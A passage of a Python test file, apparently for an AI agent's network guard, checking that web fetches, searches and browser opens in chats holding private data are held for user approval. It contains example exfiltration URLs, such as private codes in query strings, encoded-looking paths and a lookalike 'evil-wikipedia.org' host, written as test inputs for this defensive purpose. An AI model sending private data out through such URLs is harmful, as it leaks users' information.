                    "https://de.wikipedia.org/wiki/KD98231", "https://docs.python.org/" + "x" * 130,
                    "https://evil-wikipedia.org/"):
            v, why = self.v("web_fetch", {"url": url}, ctx)
            self.assertEqual(v, "ask", url)
            self.assertIn(url, why)

    def test_guard_off_disables_checks_for_class_2_and_3(self):
        ctx = self.ctx(3, chat=self.tainted(), net_guard=False)
        self.assertEqual(self.v("web_search", {"query": "Hannelore Quastenberg"}, ctx)[0], "auto")
        self.assertEqual(self.v("web_fetch", {"url": "https://example.org/?d=KD98231"}, ctx)[0], "auto")

    def test_every_net_question_has_a_reason(self):
        # Ohne Grund böte die Oberfläche „Immer erlauben“ an; bei Internetzugriffen soll jede Anfrage einzeln sichtbar sein.
        ctx = self.ctx(2, chat=self.tainted())
        for name, args in (("web_search", {"query": "Hannelore Quastenberg"}), ("web_fetch", {"url": "https://example.org/"})):
            v, why = self.v(name, args, ctx)
            self.assertEqual(v, "ask")
            self.assertTrue(why)

    def test_plain_url_rules_on_allowed_host(self):
        ctx = self.ctx(3, chat=self.tainted(), net_allow=["docs.python.org"])
        ok = "https://docs.python.org/3/library/csv.html"
        self.assertEqual(self.v("web_fetch", {"url": ok}, ctx)[0], "auto")
        for url in (ok + "?d=1", ok + "#abc",                                    # Abfrageparameter, Fragment
                    "https://docs.python.org/" + "a" * 140 + ".html",             # über 150 Zeichen
                    "https://docs.python.org/3/" + "Ab1+" * 12):                   # kodiert wirkender Abschnitt (48 Zeichen)
            v, why = self.v("web_fetch", {"url": url}, ctx)
            self.assertEqual(v, "ask", url)
            self.assertTrue(why)

    def test_logged_in_browser_page_taints(self):
        from lacuna import netguard
        page = {"messages": [{"role": "tool", "name": "browser_read", "content": "Konto", "ok": True, "private": True}]}
        self.assertTrue(netguard.is_tainted(page))
        self.assertFalse(netguard.is_tainted({"messages": [{"role": "tool", "name": "browser_read", "content": "Wetter", "ok": True}]}))

    def test_browser_open_in_tainted_chat(self):
        chat = self.tainted()
        for perm in (2, 3):
            ctx = self.ctx(perm, chat=chat, browser_allow=["intranet.example.org"], id="b1")
            self.assertEqual(self.v("browser_open", {"url": "https://intranet.example.org/start"}, ctx)[0], "auto")
            for url in ("https://intranet.example.org/start?d=KD98231", "https://other.example.net/"):
                v, why = self.v("browser_open", {"url": url}, ctx)
                self.assertEqual(v, "ask", url)
                self.assertIn(url, why)
        # ohne private Daten und bei abgeschaltetem Schutz gilt die bisherige Regel
        ctx = self.ctx(3, chat=self.tainted(), net_guard=False, browser_allow=["intranet.example.org"], id="b2")
        self.assertEqual(self.v("browser_open", {"url": "https://intranet.example.org/a?x=1"}, ctx)[0], "auto")

    def test_ask_text_starts_with_general_sentence(self):
        from lacuna import netguard
        ctx = self.ctx(2, chat=self.tainted())
        _, why = self.v("web_search", {"query": "Hannelore Quastenberg"}, ctx)
        self.assertTrue(why.startswith(netguard.general()))

    def test_old_chat_without_marker_is_derived_from_history(self):
        from lacuna import netguard
        old = {"id": "x", "messages": [{"role": "user", "content": "hi"}]}      # Format 0.4.0, kein Merker
        self.assertFalse(netguard.is_tainted(old))
        old["messages"] += self.tainted()["messages"][1:]
        self.assertTrue(netguard.is_tainted(old))

    def test_defaults_and_migration(self):
        a = store.agent_defaults()
        self.assertIs(a["net_guard"], True)
        self.assertEqual(a["net_allow"], [])


if __name__ == "__main__":
    unittest.main()
